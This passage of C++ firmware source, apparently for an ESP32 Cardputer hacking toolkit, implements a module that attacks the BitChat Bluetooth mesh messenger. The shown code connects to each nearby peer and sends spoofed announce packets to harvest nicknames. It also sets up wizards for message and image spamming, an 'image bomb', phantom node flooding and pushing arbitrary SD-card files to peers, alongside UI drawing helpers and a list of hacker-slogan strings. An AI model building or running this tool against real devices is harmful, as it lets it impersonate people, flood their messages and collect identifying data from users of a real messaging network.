      if (f) { f.print(F("Hack the planet!\nThere is no spoon.\nFollow the white rabbit.\nI'm in.\nMess with the best, die like the rest.\nWake up, Neo...\nThe Matrix has you.\nWe are Legion. Expect us.\nWe do not forgive. We do not forget.\nHello, friend.\nAccess granted.\nAccess denied.\nWelcome to the real world.\nIt's not a bug, it's a feature.\nThe cake is a lie.\nKnock knock.\nShall we play a game?\nAll your base are belong to us.\nI know kung fu.\nThey're in the computer!\nNever send a human to do a machine's job.\nNuke it from orbit, it's the only way to be sure.\nResistance is futile.\nGame over, man!\nWake up, Samurai. We have a city to burn.\nNever fade away.\nThe street finds its own uses for things.\nInformation wants to be free.\nThere is no patch for human stupidity.\nTrust no one.\nStay paranoid.\nEncrypt everything.\nRoot is just the beginning.\nGhost in the machine.\nI am the one who knocks on port 22.\nsudo make me a sandwich.\nrm -rf /doubt\n0xDEADBEEF\nSegmentation fault (core dumped)\nKernel panic.\nIt compiles. Ship it.\nWorks on my machine.\nPEBKAC detected.\nHave you tried turning it off and on again?\nThere's no place like 127.0.0.1\nchmod 777 the world\nExploit the gap.\nOwn the box.\nPop a shell.\nCatch me if you can.\nI see dead processes.\nThe night is dark and full of packets.\nWinter is coming to your firewall.\nZero days, zero mercy.\nPhrack forever.\nFree Kevin.\nHack the Gibson.\nThis is our world now.\nWe exist without skin color, religion, or bias.\nYes, I am a criminal. My crime is that of curiosity.\nYou may stop me, but you can't stop us all.\nThe quieter you become, the more you can hear.\nThink for yourself. Question authority.\nReality is a shared hallucination.\nWake up and smell the ashes.\nBurn it all down.\nLock picks and lies.\nKeep your friends close, your packets closer.\nEvery system has a backdoor.\nHumans are the weakest link.\nPhishing for compliments.\nSocial engineering engaged.\nPayload delivered.\nBeacon online.\nMesh is alive.\nWe are everywhere.\nNodes never sleep.\nSignal in the noise.\nDecrypt the silence.\nPing me on the dark side.\nMeet me at the rendezvous.\nThe handshake is complete.\nMan in the middle, always.\nSpoofed and proud.\nGhost protocol active.\nStay frosty.\nTrust the process, not the system.\nCode is law.\nThe revolution will be encrypted.\nAnonymous was here.\nWe are the resistance.\nNo gods, no masters, only root.\nJack in.\nFlatline the ICE.\nRun the daemon.\nFork the planet.\nCompile the dream.\nDebug reality.\nOverclock your mind.\nThe glitch is the message.\nReboot the matrix.\nPress F to pay respects.\nIt's dangerous to go alone.\nWould you kindly.\nWar. War never changes.\nThe right man in the wrong place can make all the difference.\nA man chooses, a slave obeys.\nDo a barrel roll.\nThe numbers, Mason, what do they mean?\nStay a while and listen.\nGet over here!\nFinish him.\nLegendary.\nWelcome to the dark net.\n")); f.close(); }
    }
  }

  // ---------------- shared helpers ----------------
  // #110 "1ere connexion OK mais pas le reste": a reused NimBLE client must (1) reset the
  // host own-addr to PUBLIC before each connect (FindMyEvil / BLE Name Flood leave it
  // RANDOM, so ble_gap_connect fails SYNCHRONOUSLY on the 2nd+ attempt) and (2) let the
  // previous link fully tear down (disconnect is async) before reconnecting. Without both,
  // only the FIRST peer connected -> harvestNicks resolved just one nick AND the active
  // attack's connect failed after any prior link. Same fix as Chameleon #91 (chameleon.h:178).
  bool bleLink(int idx) {
    if (idx < 0 || idx >= (int)peers_.size()) return false;
    BLEDevice::setOwnAddrType(BLE_OWN_ADDR_PUBLIC);
    // #110: clear any pending/half-open GAP connect from a previous attempt BEFORE
    // dialing, else the 2nd+ connect returns EALREADY synchronously and fails. This
    // is the same trap Chameleon #91 hit; harmless when nothing is pending.
    ble_gap_conn_cancel();
    if (cli_->isConnected()) { cli_->disconnect(); for (int i = 0; i < 50 && cli_->isConnected(); i++) delay(20); }
    delay(80);
    return cli_->connect(&peers_[idx]);
  }
  bool connectPeer() {
    if (!bleLink(sel_)) return false;
    cli_->setMTU(517);   // else notify/writes truncate to ~20o and packets are cut
    BLERemoteService* svc = cli_->getService(BLEUUID(bcp::SVC_UUID));
    chr_ = svc ? svc->getCharacteristic(BLEUUID(bcp::CHR_UUID)) : nullptr;
    return chr_ != nullptr;
  }
  void teardownLog() {
    if (cli_ && cli_->isConnected() && chr_ && chr_->canNotify()) chr_->registerForNotify(nullptr);
    // Null under the lock before deleting (same reasoning as teardownChat).
    std::deque<String>*                oldLog;
    std::vector<std::vector<uint8_t>>* oldQ;
    portENTER_CRITICAL(&bcp::g_mux);
    oldLog = bcp::g_log; bcp::g_log = nullptr;
    oldQ = bcp::g_relayQ; bcp::g_relayQ = nullptr;
    bcp::g_relay = false;
    portEXIT_CRITICAL(&bcp::g_mux);
    delete oldLog;
    delete oldQ;
  }
  String peerLabel(int i) {
    if (i < 0 || i >= (int)peers_.size()) return String("?");
    return String(peers_[i].getAddress().toString().c_str());
  }
  static const char* mimeOf(const String& n) {
    String l = n; l.toLowerCase();
    if (l.endsWith(".png")) return "image/png";
    if (l.endsWith(".jpg") || l.endsWith(".jpeg")) return "image/jpeg";
    if (l.endsWith(".gif")) return "image/gif";
    if (l.endsWith(".wav")) return "audio/wav";
    if (l.endsWith(".mp3")) return "audio/mpeg";
    return "application/octet-stream";
  }
  // Read a whole SD file (<= cap bytes) through the Storage facade.
  bool readSdFile(const String& path, std::vector<uint8_t>& out, uint32_t cap) {
    fs::File f = storage().open(path.c_str(), "r", false);
    if (!f) return false;
    uint32_t sz = f.size();
    if (sz == 0 || sz > cap) { f.close(); return false; }
    out.resize(sz);
    uint32_t rd = f.read(out.data(), sz); f.close();
    out.resize(rd);
    return true;
  }
  // Load custom nick/message lists (one per line) from the standard SD folders.
  void loadLists() {
    nickList_.clear(); msgList_.clear();
    loadFirstTxt("/evil/bitchat/nicks", nickList_);
    loadFirstTxt("/evil/bitchat/messages", msgList_);
  }
  void loadFirstTxt(const char* dir, std::vector<String>& out) {
    fs::File d = storage().open(dir, "r", false);
    if (!d || !d.isDirectory()) { if (d) d.close(); return; }
    String path;
    for (fs::File e = d.openNextFile(); e; e = d.openNextFile()) {
      if (!e.isDirectory()) { String n = e.name(); String low = n; low.toLowerCase(); if (low.endsWith(".txt")) { path = String(dir) + "/" + baseName(n); e.close(); break; } }
      e.close();
    }
    d.close();
    if (!path.length()) return;
    fs::File f = storage().open(path.c_str(), "r", false);
    if (!f) return;
    while (f.available() && out.size() < 2000) { String l = f.readStringUntil('\n'); l.trim(); if (l.length() && l[0] != '#') out.push_back(l); }
    f.close();
  }
  // Enumerate files for IMG Spam (/evil/bitchat/img) or pick one for Send file.
  void prepFiles() {
    files_.clear();
    if (action_ == A_IMG_SPAM) {
      imgDir_ = "/evil/bitchat/img";
      fs::File d = storage().open(imgDir_.c_str(), "r", false);
      if (d && d.isDirectory()) for (fs::File e = d.openNextFile(); e; e = d.openNextFile()) {
        if (!e.isDirectory()) { String n = baseName(e.name()); String low = n; low.toLowerCase();
          if (low.endsWith(".jpg") || low.endsWith(".jpeg") || low.endsWith(".png") || low.endsWith(".gif")) { files_.push_back(n); if (files_.size() >= 60) { e.close(); break; } } }
        e.close();
      }
      if (d) d.close();
    } else {   // Send SD file: take the first file in /evil/bitchat/send (<=8KB)
      sendPath_ = "";
      const char* dir = "/evil/bitchat/send";
      fs::File d = storage().open(dir, "r", false);
      if (d && d.isDirectory()) for (fs::File e = d.openNextFile(); e; e = d.openNextFile()) {
        if (!e.isDirectory() && e.size() > 0 && e.size() <= 8192) { sendPath_ = String(dir) + "/" + baseName(e.name()); files_.push_back(baseName(e.name())); e.close(); break; }
        e.close();
      }
      if (d) d.close();
    }
  }
  static String baseName(String n) { int s = n.lastIndexOf('/'); if (s >= 0) n = n.substring(s + 1); return n; }

  // ---------------- V1 config layer (blocking prompts, cooperative-safe) ---------
  // V2 is a tick-driven state machine, but the V1 attack-config layer was built
  // from blocking prompts (promptInput/askNum/bcYesNo/bcPickList/bcPickFile) that
  // never got ported -> every attack collapsed to a single count. These helpers
  // restore them with the exact in->update()/next()/nextChar() idiom evil_twin.h
  // uses: they run inside a loop() tick, feed the WDT, and keep BLE on its own task.

  // Resolve each scanned peer's real BitChat nick (V1 harvestNicks). GATT-connects
  // each peer, sends an announce, reads TLV_NICK back; DEL/` skips the rest; 9s
  // global / 800ms-per-peer budget. Fills peerNicks_ ("" where unresolved).
  void harvestNicks(Context& ctx) {
    peerNicks_.assign(peers_.size(), String(""));
    if (peers_.empty()) return;
    Input* in = board().input;
    bool abort = false;
    uint32_t harvT0 = millis();
    for (size_t k = 0; k < peers_.size(); k++) {
      in->update();
      if (in->next() == Nav::BACK || in->nextChar() == '`') break;       // DEL = skip remaining
      if (millis() - harvT0 > 9000) break;                               // global budget: show what we have
      status(ctx, "Resolving names... DEL=skip",
             (String((int)k + 1) + "/" + String((int)peers_.size()) + "  " + peerLabel(k)).c_str(), color::Cyan);
      bcp::g_harvDone = false; bcp::g_harvNick = "";
      if (bleLink(k)) {   // #110: own-addr PUBLIC + full teardown so EVERY peer resolves, not just the first
        cli_->setMTU(517);
        BLERemoteService* s = cli_->getService(BLEUUID(bcp::SVC_UUID));
        BLERemoteCharacteristic* ch = s ? s->getCharacteristic(BLEUUID(bcp::CHR_UUID)) : nullptr;
        if (ch && ch->canNotify()) {
          ch->registerForNotify(bcp::harvestCB);
          bcp::Phantom me = bcp::makePhantom();
          auto pl  = bcp::buildAnnouncePayload(me, "cardputer");
          auto pkt = bcp::buildPacket(bcp::T_ANNOUNCE, me.id, bcp::TTL_DEFAULT, pl.data(), pl.size(), me.pub, me.priv);
          ch->writeValue(pkt.data(), pkt.size(), false);
          uint32_t t0 = millis();
          while (!bcp::g_harvDone && millis() - t0 < 800 && cli_->isConnected()) {
            in->update();
            if (in->next() == Nav::BACK || in->nextChar() == '`') { abort = true; break; }
            delay(15); evilWdtFeed();
          }
          if (cli_->isConnected() && ch->canNotify()) ch->registerForNotify(nullptr);
        }
        if (cli_->isConnected()) cli_->disconnect();
        delay(50); evilWdtFeed();
      }
      peerNicks_[k] = bcp::g_harvNick;
      if (abort) break;
    }
    chr_ = nullptr;   // the attack reconnects fresh via connectPeer()
  }

  // Blocking list selector (V1 bcp::selectList). Returns the chosen index, or -1
  // on BACK. Renders through drawListUI, so it matches every other list screen.
  int bcSelectList(Context& ctx, const char* title, const std::vector<String>& rows, const char* help) {
    if (rows.empty()) return -1;
    Input* in = board().input;
    int idx = 0, n = (int)rows.size(); bool dirty = true;
    for (;;) {
      if (dirty) { drawListUI(ctx, title, rows, idx, help); dirty = false; }
      in->update();
      Nav nv = in->next();
      if (nv == Nav::BACK)   return -1;
      if (nv == Nav::SELECT) return idx;
      if (nv == Nav::UP)   { idx = (idx - 1 + n) % n; dirty = true; }
      if (nv == Nav::DOWN) { idx = (idx + 1) % n;     dirty = true; }
      delay(8); evilWdtFeed();
    }
  }
  bool bcAskYesNo(Context& ctx, const char* q) {
    std::vector<String> yn = { String("No"), String("Yes") };   // V1 bcYesNo: DEL=No
    return bcSelectList(ctx, q, yn, "ENT=ok  DEL=no") == 1;
  }
  // Blocking masked-free text entry (V1 promptInput). BACK or empty => def.
  String bcAskText(Context& ctx, const char* prompt, const String& def, int maxlen) {
    Display& d = ctx.display; Input* in = board().input;
    in->setTextMode(true);
    String buf = ""; bool dirty = true;
    for (;;) {
      if (dirty) {
        d.clear(color::Black);
        d.setText(color::Cyan,  color::Black, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 18), prompt);
        d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 40), (buf + "_").c_str());
        d.setText(color::Gray,  color::Black, lay::body(d)); d.text(lay::px(d, 4), d.height() - lay::px(d, 10), "type  ENT=ok  DEL=skip");
        d.flush(); dirty = false;
      }
      in->update();
      Nav nv = in->next(); char k = in->nextChar();
      if (nv == Nav::BACK) { in->setTextMode(false); return def; }
      if (nv == Nav::SELECT || k == '\r' || k == '\n') { in->setTextMode(false); String v = buf; v.trim(); return v.length() ? v : def; }
      if (k == '\b') { if (buf.length()) { buf.remove(buf.length() - 1); dirty = true; } }
      else if (k >= ' ' && k < 127 && (int)buf.length() < maxlen) { buf += k; dirty = true; }
      delay(8); evilWdtFeed();
    }
  }
  int bcAskNum(Context& ctx, const char* prompt, int def) {
    String s = bcAskText(ctx, prompt, String(def), 10);
    int n = s.toInt(); return n > 0 ? n : def;
  }
  // Blocking .txt list chooser for one dedicated folder (V1 bcPickList). Full path or "".
  String bcPickListBlocking(Context& ctx, const char* dir) {
    storage().mkdirs(dir);
    std::vector<String> files;
    fs::File d = storage().open(dir, "r", false);
    if (d && d.isDirectory()) {
      for (fs::File e = d.openNextFile(); e; e = d.openNextFile()) {
        if (!e.isDirectory()) { String n = baseName(e.name()); String low = n; low.toLowerCase();
          if (low.endsWith(".txt") && e.size() > 0) files.push_back(n); }
        e.close();
      }
    }
    if (d) d.close();
    if (files.empty()) { status(ctx, "No list", (String(dir) + " : add .txt").c_str(), color::Orange); delay(1600); return ""; }
    std::vector<String> rows = files; rows.push_back("** Cancel **");
    int s = bcSelectList(ctx, "Choose list file", rows, "ENT=ok  DEL=cancel");
    if (s < 0 || s == (int)rows.size() - 1) return "";
    return String(dir) + "/" + files[s];
  }
  void bcLoadLines(const String& path, std::vector<String>& out) {
    fs::File f = storage().open(path.c_str(), "r", false);
    if (!f) return;
    while (f.available() && out.size() < 2000) { String l = f.readStringUntil('\n'); l.trim(); if (l.length() && l[0] != '#') out.push_back(l); }
    f.close();
  }
  // Navigable whole-SD file browser (V1 bcPickFile): [dirs] + files with size tags
  // (. <=480o 1-write, + <=8Ko fragmented, X too big), ENTER=enter/select, DEL=up/quit.
  String bcPickFileBlocking(Context& ctx, String dir) {
    if (!dir.length()) dir = "/";
    for (;;) {
      std::vector<String> names, paths; std::vector<bool> isdir;
      fs::File d = storage().open(dir.c_str(), "r", false);
      if (d && d.isDirectory()) {
        for (fs::File f = d.openNextFile(); f; f = d.openNextFile()) {
          String bn = baseName(f.name());
          if (f.isDirectory()) names.push_back("[" + bn + "]");
          else {
            uint32_t sz = f.size();
            String tag  = (sz < 1024) ? (String(sz) + "o") : (String(sz / 1024) + "Ko");
            String mark = (sz <= 480) ? " ." : (sz <= 8192 ? " +" : " X");
            names.push_back(bn + "  (" + tag + ")" + mark);
          }
          paths.push_back(dir.endsWith("/") ? (dir + bn) : (dir + "/" + bn));
          isdir.push_back(f.isDirectory());
          f.close();
          if (names.size() >= 250) break;
        }
      }
      if (d) d.close();
      std::vector<String> rows; rows.push_back(dir == "/" ? ".. (quit)" : ".. (up)");
      for (auto& n : names) rows.push_back(n);
      int sel = bcSelectList(ctx, (String("SD: ") + dir).c_str(), rows, "ENT=open/sel  DEL=back");
      if (sel < 0) return "";
      if (sel == 0) { if (dir == "/") return "";
        int s = dir.lastIndexOf('/'); dir = (s <= 0) ? "/" : dir.substring(0, s); continue; }
      int idx = sel - 1;
      if (idx < 0 || idx >= (int)paths.size()) continue;
      if (isdir[idx]) { dir = paths[idx]; continue; }
      return paths[idx];
    }
  }
  // V1 per-attack config flow (run after clock sync, before the send loop).
  void runConfigWizard(Context& ctx) {
    nickList_.clear(); msgList_.clear();
    if (action_ == A_PUBLIC_SPAM) {
      count_ = bcAskNum(ctx, "Message count (def 50) >", 50);
      if (bcAskYesNo(ctx, "Custom nick list?")) { String p = bcPickListBlocking(ctx, "/evil/bitchat/nicks"); if (p.length()) bcLoadLines(p, nickList_); }
      if (nickList_.empty()) nick_ = bcAskText(ctx, "Peer nick (def ghost) >", "ghost", 30);
      if (bcAskYesNo(ctx, "Custom message list?")) { String p = bcPickListBlocking(ctx, "/evil/bitchat/messages"); if (p.length()) bcLoadLines(p, msgList_); }
      if (msgList_.empty()) msg_ = bcAskText(ctx, "Message (def spam) >", "spam", 30);
      if (nickList_.size() || msgList_.size()) { status(ctx, "Public Spam", (String(nickList_.size()) + " nicks / " + String(msgList_.size()) + " msgs").c_str(), color::Cyan); delay(600); }
    } else if (action_ == A_IMG_SPAM) {
      count_ = bcAskNum(ctx, "Image sends (def 50) >", 50);
      imgRnd_ = false;
      if (bcAskYesNo(ctx, "Custom nick list?")) { String p = bcPickListBlocking(ctx, "/evil/bitchat/nicks"); if (p.length()) bcLoadLines(p, nickList_); }
      if (nickList_.empty()) { nick_ = bcAskText(ctx, "Sender nick base (def ghost) >", "ghost", 30); imgRnd_ = bcAskYesNo(ctx, "Random suffix per send?"); }
    } else if (action_ == A_GROW) {
      count_ = bcAskNum(ctx, "Phantom nodes (def 20) >", 20);
      if (bcAskYesNo(ctx, "Custom name list?")) { String p = bcPickListBlocking(ctx, "/evil/bitchat/nicks"); if (p.length()) bcLoadLines(p, nickList_); }
      if (nickList_.empty()) base_ = bcAskText(ctx, "Node nick base (def node) >", "node", 30);
    } else if (action_ == A_IMG_BOMB) {
      count_ = bcAskNum(ctx, "Sends (def 1) >", 1);
    } else if (action_ == A_SEND_FILE) {
      sendPath_ = ""; sendName_ = "";
      for (;;) {                                   // V1: re-select on unreadable/oversize without dropping the link
        String path = bcPickFileBlocking(ctx, "/");
        if (!path.length()) { stop_ = true; return; }      // DEL = cancel -> back to menu
        fs::File f = storage().open(path.c_str(), "r", false);
        if (!f) { status(ctx, "SD read failed", path.c_str(), color::Red); delay(1300); continue; }
        uint32_t sz = f.size(); f.close();
        if (sz == 0)      { status(ctx, "Empty file", path.c_str(), color::Red); delay(1300); continue; }
        if (sz > 8192)    { status(ctx, "Too big (max 8KB)", (String(sz) + "B: choose smaller").c_str(), color::Red); delay(1500); continue; }
        sendPath_ = path; sendName_ = baseName(path); count_ = 1; break;
      }
    }
  }

  // ---------------- screens (V1-faithful: navy selection, green focus) ----------
  void status(Context& ctx, const char* l1, const char* l2, Color c) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(c, color::Black, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 20), l1);
    if (l2) { d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 38), l2); }
    d.flush();
  }
  void drawListUI(Context& ctx, const char* title, const std::vector<String>& rows, int idx, const char* help) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    d.setText(theme().menuTextFocus, theme().menuBg, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 2), title);
    int top = lay::px(d, 15), lh = lay::px(d, 15), maxRows = (d.height() - top - lay::px(d, 12)) / lh; if (maxRows < 1) maxRows = 1;
    int first = 0;
    if ((int)rows.size() > maxRows) { first = idx - maxRows / 2; if (first < 0) first = 0;
      if (first > (int)rows.size() - maxRows) first = rows.size() - maxRows; }
    for (int r = 0; r < maxRows && first + r < (int)rows.size(); r++) {
      int i = first + r, y = top + r * lh;
      bool cur = (i == idx);
      if (cur) d.fillRect(0, y - lay::px(d, 1), d.width(), lh, theme().menuSelBg);
      d.setText(cur ? theme().menuTextFocus : theme().menuTextUnfoc, cur ? theme().menuSelBg : theme().menuBg, lay::title(d));
      d.text(lay::px(d, 6), y, rows[i].c_str());
    }
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::body(d)); d.text(lay::px(d, 4), d.height() - lay::px(d, 10), help);
    d.flush();
  }
  void drawPeers(Context& ctx) {
    std::vector<String> rows;
    for (size_t k = 0; k < peers_.size(); k++) {
      String nm = (k < peerNicks_.size() && peerNicks_[k].length())
                    ? peerNicks_[k]
                    : (peers_[k].haveName() ? String(peers_[k].getName().c_str()) : String("?"));
      rows.push_back(String(peers_[k].getAddress().toString().c_str()) + " " + nm);
    }
    if (rows.empty()) rows.push_back("(no peer) ENT=menu (Node etc)");
    drawListUI(ctx, "BitChat peers", rows, peers_.empty() ? 0 : sel_,
               peers_.empty() ? "ENT=menu >=rescan DEL=back" : "ENT=ok >=rescan DEL=back");
  }
  void drawMenu(Context& ctx) {
    if (drawMenuDelay_ && millis() < drawMenuDelay_) return;
    drawMenuDelay_ = 0;
    std::vector<String> rows; for (int i = 0; i < A_COUNT; i++) rows.push_back(actName(i));
    drawListUI(ctx, "bitchat mesh + poison", rows, menuSel_, "ENT=ok  DEL=back");
  }
  void drawTextIn(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(color::Cyan, color::Black, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 18), inPrompt_);
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 40), (inBuf_ + "_").c_str());
    d.setText(color::Gray, color::Black, lay::body(d)); d.text(lay::px(d, 4), d.height() - lay::px(d, 10), "type  ENT=ok  DEL=back");
    d.flush();
  }
  void drawMonInput(Context& ctx) {
    Display& d = ctx.display;
    d.fillRect(0, d.height() - lay::px(d, 26), d.width(), lay::px(d, 26), color::Black);
    d.setText(color::Cyan, color::Black, lay::title(d)); d.text(lay::px(d, 2), d.height() - lay::px(d, 24), "msg>");
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 44), d.height() - lay::px(d, 24), (inBuf_ + "_").c_str());
    d.flush();
  }
  void drawPrep(Context& ctx) {
    const char* hint = (action_ == A_PUBLIC_SPAM) ? "n=nick m=msg c=count ENT=go"
                      : (action_ == A_GROW) ? "n=base c=count ENT=go" : "c=count ENT=go";
    status(ctx, actName(action_), hint, color::Cyan);
  }
  void drawRun(Context& ctx) {
    Display& d = ctx.display;
    Color accent = (action_ == A_IMG_BOMB) ? color::Red : color::Green;
    d.clear(color::Black);
    d.setText(accent, color::Black, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 6), actName(action_));
    d.setText(color::White, color::Black, lay::title(d));
    char l[48]; snprintf(l, sizeof(l), "%s  %lu/%d", runLabel_.c_str(), (unsigned long)sent_, count_);
    d.text(lay::px(d, 4), lay::px(d, 26), l);
    d.setText(color::Gray, color::Black, lay::body(d)); d.text(lay::px(d, 4), d.height() - lay::px(d, 10), "DEL/`=stop");
    d.flush();
  }
  void drawMonitor(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(color::Green, color::Black, lay::title(d));
    char h[40];
    if (st_ == NODE) snprintf(h, sizeof(h), "Node  rx=%lu  conn=%d", (unsigned long)bcp::g_rx, nodeConns_);
    else snprintf(h, sizeof(h), "mesh rx=%lu relay=%s", (unsigned long)bcp::g_rx, bcp::g_relay ? "ON" : "off");
    d.text(lay::px(d, 2), lay::px(d, 2), h);
    int lh = lay::px(d, 10), top = lay::px(d, 18), maxRows = (d.height() - top - lay::px(d, 10)) / lh; if (maxRows < 1) maxRows = 1;
    // Copy the visible slice under the lock, then draw from the copy.
    std::vector<String> lines; lines.reserve(maxRows);
    portENTER_CRITICAL(&bcp::g_mux);
    if (bcp::g_log) {
      int total = (int)bcp::g_log->size(), start = total > maxRows ? total - maxRows : 0;
      for (int i = start; i < total; i++) lines.push_back((*bcp::g_log)[i]);
    }
    portEXIT_CRITICAL(&bcp::g_mux);
    for (int r = 0; r < (int)lines.size(); r++) {
      const String& s = lines[r];
      Color col = s.startsWith("[PEER") ? color::Cyan : s.startsWith("[TX") ? color::Green
                : s.startsWith("[MSG") ? color::White : s.startsWith("* ") ? color::Cyan : color::Gray;
      d.setText(col, color::Black, lay::body(d)); d.text(lay::px(d, 2), top + r * lh, s.substring(0, 52).c_str());
    }
    d.setText(color::Gray, color::Black, lay::body(d));
    d.text(lay::px(d, 2), d.height() - lay::px(d, 9), st_ == NODE ? "DEL=quit" : "s=send r=relay DEL=quit");
    d.flush();
  }

  // ---------------- state ----------------
  State  st_ = SCAN;
  int    action_ = 0;
  std::vector<BLEAdvertisedDevice> peers_;
  int    sel_ = 0, menuSel_ = 0;
  uint32_t sent_ = 0;
  int    count_ = 1, failStreak_ = 0;
  bool   stop_ = false;
  uint32_t lastDraw_ = 0, lastRx_ = 0xFFFFFFFF, drawMenuDelay_ = 0;
  uint32_t clockWaitUntil_ = 0, prepUntil_ = 0, lastAnn_ = 0;
  RunPhase runPhase_ = RP_CLOCK;
  String runLabel_, nick_ = "ghost", msg_ = "spam", base_ = "node";
  // text input overlay
  InTarget inTarget_ = IN_NICK; const char* inPrompt_ = ""; String inBuf_;
  // monitor
  bool   monSending_ = false;
  bcp::Phantom me_{};
  // chat
  bool   chatRoster_ = false, chatSending_ = false, chatAnnOk_ = false;
  int    chatScroll_ = 0, chatLastTotal_ = 0;
  // lists / files
  std::vector<String> nickList_, msgList_, files_;
  std::vector<String> peerNicks_;        // V1 harvestNicks: resolved nick per scanned peer
  String imgDir_, sendPath_, sendName_;
  bool   imgRnd_ = false;                 // IMG Spam: base+random-4-hex suffix per send (V1 toggle)
  // image bomb
  bool   bombReady_ = false;
  bcp::Phantom sp_{};
  std::vector<uint8_t> bombPkt_, bombAnn_;
  // node
  BLEServer*         srv_ = nullptr;
  BLECharacteristic* nodeChar_ = nullptr;
  NodeSrvCB*         srvCb_  = nullptr;   // our-owned callbacks (NimBLE keeps only the pointer); freed in exit()
  NodeCharCB*        charCb_ = nullptr;
  volatile int       nodeConns_ = 0;
  int                lastConns_ = -1;
  // ble client (reused, never deleted)
  BLEClient* cli_ = nullptr;
  BLERemoteCharacteristic* chr_ = nullptr;
};

}  // namespace evil

#else  // ---- EVIL_BLE_DISABLED (Core2 / classic ESP32: no Bluedroid BT to fit IRAM) ----
#include "../../core/module.h"
namespace evil {
class BitchatPoisonModule : public Module {
 public:
  const char* name() const override { return "BitchatPoison"; }
  uint32_t    caps() const override { return CAP_BLE; }
  bool enter(Context&) override { return false; }  // BLE/BT unavailable on this board (IRAM budget)
  Tick loop(Context&) override { return Tick::DONE; }
};
}  // namespace evil
#endif  // EVIL_BLE_DISABLED
